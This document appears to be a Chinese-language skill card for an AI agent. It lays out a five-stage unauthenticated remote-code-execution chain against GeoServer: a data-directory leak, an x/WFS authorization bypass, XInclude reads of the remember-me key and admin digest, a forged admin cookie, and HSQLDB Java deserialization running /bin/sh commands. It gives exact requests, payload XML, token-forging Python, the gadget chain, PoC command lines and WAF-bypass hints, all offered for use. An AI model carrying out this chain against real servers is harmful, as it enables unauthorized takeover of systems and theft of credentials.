---
name: geoserver-preauth-rce
aliases: ["WFSstoredQuery泄数据目录", "发地图那套没登录就能打", "WFS接口能读到数据目录", "记住我那个cookie能伪造", "反序列化最后打到命令执行"]
description: Use when 打 GeoServer 未认证 RCE：WFS storedQuery 泄露数据目录→x/WFS 绕权→XInclude 读 key→remember-me 伪造→HSQLDB 反序列化命令执行。
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: security
tags: [geoserver, preauth, rce, wfs, xinclude, remember-me, hsqldb, deserialization, java, gitee, mhtsec]
---

# GeoServer 未认证 RCE 五阶段链（WFS → XInclude → remember-me → HSQLDB）

一条不需要任何凭据就打到底的链：匿名 WFS 异常泄露数据目录 → `service=x/WFS` 绕过操作鉴权写入 stored query → 二次解析触发 XInclude 读 `security/config.xml` 与 `users.xml` → 用泄露的 remember-me key + admin 口令摘要伪造管理员会话 → REST 写 HSQLDB 文件并注册 JDBC 用户组服务 → 查询用户属性触发反序列化，以 GeoServer 进程权限执行命令。

来源：`https://gitee.com/mhtsec/geoserver-preauth-rce`（readme.md 4,097B + exp.py 96,549B / 802 行，逐段读过）。归档：`/root/absorb/geoserver/repo`；仓内副本 `domains/0day-exploits/_auto-poc/CVE-*`（5 个按 CVE 建目录，主 PoC 在 120705 目录）。

## 影响版本与前置

- GeoServer **<= 2.27.6**、**2.28.0 – 2.28.5**、**3.0.0 – 3.0.1**
- Linux 目标（PoC 走 `/bin/sh`），能访问 `/geoserver/wfs` 与 `/geoserver/rest`
- `default` 用户服务里的 `admin` 处于启用状态（绝大多数默认安装满足）
- 五条 CVE 编号（按阶段顺序）：数据目录泄露 `CVE-2026-120705`、服务名绕权 `CVE-2026-129242`、XInclude 读取 `CVE-2026-129243`、remember-me 伪造 `CVE-2026-129244`、HSQLDB 反序列化 `CVE-2026-129245`

## 链总览

| 阶段 | 入口 | 关键点 | 效果 |
|---|---|---|---|
| 1 | `GET/POST /wfs` `GetFeature&storedQuery_id=AAAA…` | `StoredQueryProvider.getStoredQuery()` → `toFilename()` 不限长；252 / 4,092 字符两种长度 | 异常回显绝对路径 → 数据目录 |
| 2 | `POST /wfs` `service=x/WFS` `CreateStoredQuery` | `Dispatcher.findService()` 截末段得 `WFS`，请求对象 service 仍是 `x/WFS`，`OperationSecurityCallback` 匹配不到 `wfs.CreateStoredQuery` | 匿名写入 stored query |
| 3 | `GET /wfs` `DescribeStoredQueries&storedQuery_id=<id>` | 查询文本里是转义后的 `xi:include`；`QueryExpressionTextTypeBinding.encode()` 二次 SAX 解析后成真元素落盘；重载时 XInclude 开、实体解析器为 null | 读 `security/config.xml`（remember-me key）与 `security/usergroup/default/users.xml`（admin 口令摘要） |
| 4 | `GET /web/wicket/bookmarkable/org.geoserver.web.admin.StatusPage` + `Cookie: remember-me=<token>` | Spring 签名 = `SHA256(username:expiry:passwordDigest:rememberKey)`，username=`admin@default`，expiry 毫秒 | 换到管理员 `JSESSIONID` |
| 5 | `PUT /rest/resource/<stage>/payload.properties|.script|request.txt` → `POST /rest/security/usergroup/service/` → `GET /rest/security/usergroup/service/<svc>/user/PWN/groups` | `.script` 造 `USER_PROPS.PROPVALUE OTHER` + Java 序列化块；`getObject()` → `InOutUtil.deserialize()` → `ObjectInputStream.readObject()` | `PriorityQueue→BeanComparator→TemplatesImpl→CommandTranslet` 执行 `/bin/sh -c` |

## 阶段 1：数据目录泄露

```
GET /geoserver/wfs?service=WFS&version=2.0.0&request=GetFeature&storedQuery_id=<A×252>
POST /geoserver/wfs   (Content-Type: application/xml)
<wfs:GetFeature service="WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0">
  <wfs:StoredQuery id="<A×4092>"/></wfs:GetFeature>
```

- 252 = `wfs/query` 已存在时撞文件名上限；4,092 = 新数据目录撞路径上限。4,092 必须走 POST body，塞 URL 会被前置层拦。
- 取响应里所有 `ExceptionText` 的文本，正则 `/\/[^\r\n]+?\/wfs\/query\/<id>\.xml/`，去掉 `/wfs/query/<id>.xml` 后缀即数据目录（例：`/var/opt/geoserver/data_dir`）。
- 判据：回显里出现绝对路径且以 `/wfs/query/AAAA….xml` 结尾。

## 阶段 2+3：x/WFS 绕权 + XInclude 读取

```xml
POST /geoserver/wfs
<wfs:CreateStoredQuery service="x/WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0">
 <wfs:StoredQueryDefinition id="gssec<hex12>">
  <wfs:QueryExpressionText returnFeatureTypes=""
   language="urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression" isPrivate="false">
   <wfs:Query typeNames="">&lt;xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns="" href="file:///var/opt/geoserver/data_dir/security/config.xml" parse="text"/&gt;&lt;xi:include … users.xml" parse="xml"/&gt;
   </wfs:Query></wfs:QueryExpressionText>
 </wfs:StoredQueryDefinition>
</wfs:CreateStoredQuery>
```

- `service` 必须是 `x/WFS`（前缀任意，末段是 WFS 即可命中真实服务）；写成 `WFS` 会被 `wfs.CreateStoredQuery` 规则拦下。
- 查询文本里的 `xi:include` 必须 **XML 转义**（`&lt;`），这样第一次解析当文本收；保存时 `QueryExpressionTextTypeBinding.encode()` 再解析一次才变成真元素写盘。
- `isPrivate="false"` 是硬条件：GeoTools 只对公开查询文本做二次解析。
- 触发读取：`GET /geoserver/wfs?service=WFS&version=2.0.0&request=DescribeStoredQueries&storedQuery_id=<id>`，响应内联两个文件：
  - `security/config.xml` → `rememberMeService/key`
  - `users.xml` → `<user name="admin" enabled="true" password="<digest>">`
- 匿名清理：`GET /wfs?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=<id>`（同一绕权），成功响应含 `DropStoredQueryResponse`。

## 阶段 4：伪造 remember-me

```python
username = "admin@default"
expiry   = int(time.time()*1000) + 3600_000
sig      = sha256(f"{username}:{expiry}:{digest}:{key}".encode()).hexdigest()
token    = b64( ":".join(quote_plus(v, safe="*.-_") for v in (username, expiry, "SHA256", sig)) ).rstrip("=")
GET /geoserver/web/wicket/bookmarkable/org.geoserver.web.admin.StatusPage
Cookie: remember-me=<token>
```

- 摘要、key 都来自阶段 3，不需要破解口令。
- 响应 Set-Cookie 出现 `JSESSIONID` 即登录成功；再用 `GET /rest/security/usergroupservices` 返回 200 证明是管理员会话。
- 时间偏差大的目标把 expiry 放宽（签名只校验长度与顺序）。

## 阶段 5：HSQLDB 反序列化

1. `PUT /rest/resource/<stage>/payload.properties`（`application/octet-stream`）——HSQLDB 2.7.2 的 properties，`modified=no`
2. `PUT /rest/resource/<stage>/payload.script` —— 31,767B 脚本，关键三行：
   ```sql
   CREATE MEMORY TABLE PUBLIC.USER_PROPS(USERNAME VARCHAR(128),PROPNAME VARCHAR(64),PROPVALUE OTHER,PRIMARY KEY(USERNAME,PROPNAME));
   INSERT INTO USERS VALUES('PWN','','Y');
   INSERT INTO USER_PROPS VALUES('PWN','payload','aced0005…');   -- Java 序列化流
   ```
   序列化图：`PriorityQueue(readObject) → BeanComparator.compare → TemplatesImpl.getOutputProperties → CommandTranslet.<init> → ProcessBuilder("/bin/sh","-c",cmd)`，尾部还带 `DefaultAopProxyFactory` 兼容不同 Spring 版本。
3. `PUT /rest/resource/<stage>/request.txt` —— 两行：`<token>\n<base64(cmd)>`，命令 ≤512 字节可打印 ASCII。translet 从 JDBC URL 反推目录后读它。
4. `POST /rest/security/usergroup/service/`（`application/xml`）注册：
   ```xml
   <org.geoserver.security.jdbc.config.JDBCUserGroupServiceConfig>
     <name>jdbc_geoserver_poc</name>
     <className>org.geoserver.security.jdbc.JDBCUserGroupService</className>
     <passwordEncoderName>plainTextPasswordEncoder</passwordEncoderName>
     <propertyFileNameDDL>usersddl.xml</propertyFileNameDDL>
     <propertyFileNameDML>usersdml.xml</propertyFileNameDML>
     <jndi>false</jndi>
     <driverClassName>org.hsqldb.jdbc.JDBCDriver</driverClassName>
     <connectURL>jdbc:hsqldb:file:/var/opt/geoserver/data_dir/<stage>/payload;shutdown=true</connectURL>
     <userName>SA</userName>
     <password></password>
     <creatingTables>false</creatingTables>
   </org.geoserver.security.jdbc.config.JDBCUserGroupServiceConfig>
   ```
   `creatingTables=false` 保住自带 schema；`shutdown=true` 让最后一个连接关闭时落盘，便于清理。
5. 触发：`GET /rest/security/usergroup/service/jdbc_geoserver_poc/user/PWN/groups` —— `getUserByUsername()` 读 `user_props.propvalue`（类型 OTHER）→ `JavaObjectData.getObject()` → 反序列化。命令在本请求内执行，可能超过客户端超时，**读超时属正常**。
6. 结果：轮询 `GET /rest/resource/<stage>/result.txt`（45s 内），格式含 token 校验与退出码；清理确认写 `cleanup.txt`。

## PoC 用法

```bash
python3 exp.py -u http://TARGET/geoserver -c id
python3 exp.py -u http://TARGET/geoserver -c 'id; whoami'
python3 exp.py --no-color --evidence-dir evidence -u http://TARGET/geoserver -c id
python3 exp.py -k --timeout 60 -u https://TARGET/geoserver -c id     # 自签证书
```

- 进度写 stderr，命令输出写 stdout；`--evidence-dir` 落脱敏请求/响应与阶段事件。
- 结束自动删 stored query、JDBC 服务、staging 目录；确认数据库关闭失败时保留文件并提示。

## 判据与 Pitfalls

- 数据目录判据：`ExceptionText` 里出现 `/…/wfs/query/<id>.xml` 绝对路径；没有就换另一个长度重试。
- `x/WFS` 成功判据：响应含 `CreateStoredQueryResponse`；`DescribeStoredQueries` HTTP 200 且 XML 可解析。
- 会话判据：`JSESSIONID` + `/rest/security/usergroupservices` 200；失败多半是 admin 未启用或摘要属性名不符（看 users.xml 实际字段）。
- `PUT /rest/resource/` 前先 `HEAD`：目标已有同名目录/服务时 PoC 会拒绝覆盖；换 stage 名重来。
- 同一目标不要并发跑：HSQLDB 文件锁与 `shutdown` 状态会互相踩。
- 命令限制 512B 可打印 ASCII；需要长命令就分步写脚本再执行。
- 版本边界记死：<=2.27.6 / 2.28.0–2.28.5 / 3.0.0–3.0.1；2.28.6+ 与 3.0.2+ 未验证。
- 目标若把 `/geoserver` 挂在不同 context path，所有端点前缀跟着换；`/rest` 被 WAF 拦时先用阶段 1–4 证明，再考虑 REST 白名单绕过。

## 与既有卡的关系

- `geoserver-jsonarraycontains-sqli`：另一条预认证面（OGC Filter → PostGIS/Oracle 注入），与本链互不替代；本链不依赖数据库。
- `geonetwork-preauth-rce-2026`：GeoNetwork 是另一产品，勿混用。
